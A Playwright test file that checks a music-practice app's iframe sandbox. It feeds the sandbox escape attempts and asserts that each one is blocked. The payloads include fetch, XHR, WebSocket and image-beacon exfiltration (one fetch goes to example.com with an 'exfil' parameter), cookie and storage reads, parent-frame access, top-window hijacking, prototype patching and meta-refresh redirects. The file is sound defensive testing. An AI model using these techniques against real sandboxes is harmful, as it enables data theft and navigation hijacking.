import { expect, test } from "@playwright/test";
import { consolePanel, openCode, runTool, status, toolFile, toolFrame } from "./helpers";

// Every way out of the sandbox we can think of. Each attempt records "blocked" or "ALLOWED: …".
const ESCAPE_ATTEMPTS = String.raw`
<pre id="out"></pre>
<script>
  const results = {};
  const out = document.getElementById("out");
  async function attempt(name, fn) {
    try {
      const value = await Promise.race([fn(), new Promise((_, reject) => setTimeout(() => reject(new Error("timeout")), 2000))]);
      results[name] = "ALLOWED: " + String(value).slice(0, 60);
    } catch (error) {
      results[name] = "blocked";
    }
    out.textContent = JSON.stringify(results);
  }
  (async () => {
    await attempt("fetch-app", () => fetch("http://localhost:5173/").then((r) => r.status));
    await attempt("fetch-sandbox", () => fetch("http://127.0.0.1:5174/run.html").then((r) => r.status));
    await attempt("fetch-sandbox-escape", () => fetch("http://127.0.0.1:5174/sounds/../run.html").then((r) => r.status));
    await attempt("samples", () => fetch("http://127.0.0.1:5174/sounds/ms-basic/manifest.json").then((r) => r.status));
    await attempt("fetch-external", () => fetch("https://example.com/?exfil=1").then((r) => r.status));
    await attempt("xhr", () => new Promise((resolve, reject) => {
      const xhr = new XMLHttpRequest();
      xhr.open("GET", "http://localhost:5173/?exfil=xhr");
      xhr.onload = () => resolve(xhr.status);
      xhr.onerror = () => reject(new Error("xhr"));
      xhr.send();
    }));
    await attempt("websocket", () => new Promise((resolve, reject) => {
      const socket = new WebSocket("ws://localhost:5173/");
      socket.onopen = () => resolve("open");
      socket.onerror = () => reject(new Error("ws"));
    }));
    await attempt("image", () => new Promise((resolve, reject) => {
      const image = new Image();
      image.onload = () => resolve("loaded");
      image.onerror = () => reject(new Error("img"));
      image.src = "http://localhost:5173/favicon.ico?exfil=img";
    }));
    await attempt("cookie", () => document.cookie);
    await attempt("localStorage", () => localStorage.length);
    await attempt("indexedDB", () => new Promise((resolve, reject) => {
      const request = indexedDB.open("x");
      request.onsuccess = () => resolve("opened");
      request.onerror = () => reject(new Error("idb"));
    }));
    await attempt("parent-dom", () => window.parent.document.title);
    await attempt("top-url", () => window.top.location.href);
    await attempt("top-navigation", () => { window.top.location.href = "http://localhost:5173/?hijacked"; return "navigated"; });
    await attempt("popup", () => { const win = window.open("http://localhost:5173/?popup"); if (!win) throw new Error("null"); return "opened"; });
    await attempt("webrtc", () => new RTCPeerConnection());
    await attempt("save-too-big", () => lab.save("x".repeat(200000)));
    await attempt("storage", () => lab.save({ ok: true }).then(() => lab.load()).then((value) => JSON.stringify(value)));
    out.dataset.done = "true";
  })();
</script>`;

test("blocks network, storage, parent access, navigation and popups", async ({ page, context }) => {
  const leaked: string[] = [];
  page.on("requestfinished", (request) => {
    if (/exfil|hijacked|popup/.test(request.url())) leaked.push(request.url());
  });
  const popups: string[] = [];
  context.on("page", (popup) => popups.push(popup.url()));

  await runTool(page, toolFile("escape-attempts", ESCAPE_ATTEMPTS));
  const out = toolFrame(page).locator("#out");
  await expect(out).toHaveAttribute("data-done", "true", { timeout: 20_000 });
  const results = JSON.parse((await out.textContent()) ?? "{}") as Record<string, string>;

  // The two allowed channels: the tool's own storage and the SDK's sample library.
  const { storage, samples, ...escapes } = results;
  expect(storage).toBe('ALLOWED: {"ok":true}');
  expect(samples).toBe("ALLOWED: 200");
  for (const [name, result] of Object.entries(escapes)) expect(result, name).toBe("blocked");
  expect(Object.keys(escapes)).toHaveLength(16);

  // The tool could not navigate the app: we are still on its workshop page.
  expect(page.url()).toBe("http://localhost:5173/t/escape-attempts/edit");
  expect(leaked).toEqual([]);
  expect(popups).toEqual([]);
  await openCode(page);
  await expect(consolePanel(page)).toContainText("Blocked by the sandbox (connect-src)");
});

test("loads sampled instruments and drums from the sandbox's sound library", async ({ page }) => {
  await runTool(page, toolFile("samples", `
    <output id="result">loading</output>
    <script>
      (async () => {
        await lab.sound.load("piano", "cello", "drums");
        lab.sound.note("C4", "8n", undefined, { instrument: "cello" });
        lab.sound.drum("snare");
        lab.sound.click(undefined, { sound: "woodblock", accent: true });
        document.getElementById("result").textContent = ["piano", "cello", "drums", "keys"].map((n) => n + ":" + lab.sound.isLoaded(n)).join(" ");
      })().catch((e) => { document.getElementById("result").textContent = "failed: " + e.message; });
    </script>`));
  await expect(toolFrame(page).locator("#result")).toHaveText("piano:true cello:true drums:true keys:true", { timeout: 15_000 });
  await openCode(page);
  await expect(consolePanel(page).locator("li.error, li.warn")).toHaveCount(0);
});

test("kills a tool that navigates its own frame", async ({ page }) => {
  await runTool(page, toolFile("self-navigation", `<script>setTimeout(() => { location.href = "http://localhost:5173/?escaped"; }, 300);</script>`), "navigated");
  await expect(page.getByRole("alert")).toContainText("tried to leave the sandbox");
  await expect(page.locator("iframe.tool-iframe")).toHaveCount(0);
});

// Links and refresh tags are stopped inside the frame, before any request is sent, and the tool
// keeps running.
const LINKS: Record<string, string> = {
  "scripted-click": `<script>setTimeout(() => { const a = document.createElement("a"); a.href = "http://localhost:5173/?escaped=link"; document.body.append(a); a.click(); }, 300);</script>`,
  "clicked-by-user": `<a id="go" href="https://example.com/?escaped=user"><span id="inner">go</span></a>`,
  "patched-prototypes": `<script>setTimeout(() => { Event.prototype.preventDefault = () => {}; Element.prototype.closest = () => null; const a = document.createElement("a"); a.href = "http://localhost:5173/?escaped=patched"; document.body.append(a); a.click(); }, 300);</script>`,
  "refresh-tag": `<meta http-equiv="refresh" content="0;url=http://localhost:5173/?escaped=meta">`,
  "base-tag": `<base href="http://localhost:5173/?escaped=base">`,
};

for (const [name, html] of Object.entries(LINKS)) {
  test(`links and refresh tags in a tool go nowhere: ${name}`, async ({ page }) => {
    const leaked: string[] = [];
    page.on("request", (request) => {
      if (/escaped/.test(request.url())) leaked.push(request.url());
    });
    await runTool(page, toolFile(`links-${name}`, `<p id="alive">alive</p>${html}`));
    if (name === "clicked-by-user") await toolFrame(page).locator("#inner").click();
    await page.waitForTimeout(1000);
    expect(leaked).toEqual([]);
    await expect(status(page)).toHaveText("running");
    await expect(toolFrame(page).locator("#alive")).toHaveText("alive");
  });
}

test("same-page links and history changes still work inside a tool", async ({ page }) => {
  await runTool(page, toolFile("same-document", `
    <a id="jump" href="#later">jump</a><p id="later">later</p><output id="out"></output>
    <script>
      setTimeout(() => {
        document.getElementById("jump").click();
        history.pushState({}, "", "#pushed");
        document.getElementById("out").textContent = location.hash;
      }, 300);
    </script>`));
  await expect(toolFrame(page).locator("#out")).toHaveText("#pushed");
  await expect(status(page)).toHaveText("running");
});

test("kills a frozen tool while the app stays responsive", async ({ page }) => {
  await runTool(page, toolFile("infinite-loop", `<p>About to freeze</p><script>setTimeout(() => { while (true) {} }, 300);</script>`));
  await expect(status(page)).toHaveText("unresponsive", { timeout: 10_000 });
  await expect(page.getByRole("alert")).toContainText("stopped responding");

  // The app itself was never blocked: it still reacts immediately.
  const toggle = page.getByRole("button", { name: /theme/i });
  const before = await toggle.textContent();
  await toggle.click();
  await expect(toggle).not.toHaveText(before ?? "");

  // A fresh tool runs again once the frozen one is gone.
  await expect(page.getByRole("button", { name: "Restart tool" })).toBeVisible();
  // The browser may need a moment to tear down the frozen process; allow the app's boot timeout.
  await page.getByTestId("source").fill(toolFile("healthy", `<p id="ok">fine</p>`));
  await page.getByTestId("run").click();
  await expect(status(page)).toHaveText("running", { timeout: 15_000 });
  await expect(toolFrame(page).locator("#ok")).toHaveText("fine");
});

test("forwards errors, console output and dialog notices", async ({ page }) => {
  await runTool(page, toolFile("noisy", `
    <script>
      console.log("hello from the tool", { bars: 4 });
      alert("hi");
      window.parent.postMessage({ type: "evil", payload: 1 }, "*");
      Promise.reject(new Error("async oops"));
      lab.clock.nope();
    </script>`));
  await openCode(page);
  const panel = consolePanel(page);
  await expect(panel).toContainText('hello from the tool {"bars":4}');
  await expect(panel).toContainText("alert() is not available in tools");
  await expect(panel).toContainText("lab.clock.nope is not a function");
  await expect(panel).toContainText("Unhandled promise rejection: Error: async oops");
  await expect(panel).toContainText("Ignored a malformed message from the tool");
});

test("persists saved progress between runs", async ({ page }) => {
  const counter = toolFile("counter", `
    <output id="n"></output>
    <script>
      lab.load().then(async (saved) => {
        const n = (saved?.n ?? 0) + 1;
        await lab.save({ n });
        document.getElementById("n").textContent = String(n);
      });
    </script>`);
  await page.goto("/");
  await page.evaluate(() => localStorage.removeItem("practice-lab:progress:counter"));
  await runTool(page, counter);
  await expect(toolFrame(page).locator("#n")).toHaveText("1");
  await page.getByRole("button", { name: "Restart", exact: true }).click();
  await expect(toolFrame(page).locator("#n")).toHaveText("2");
});

test("shows manifest errors instead of running", async ({ page }) => {
  await page.goto("/new");
  await openCode(page);
  await page.getByTestId("source").fill('<script type="application/lab-manifest">{"id":"x"}</script><p>hi</p>');
  await page.getByTestId("run").click();
  await expect(page.getByRole("alert")).toContainText("Invalid manifest");
});
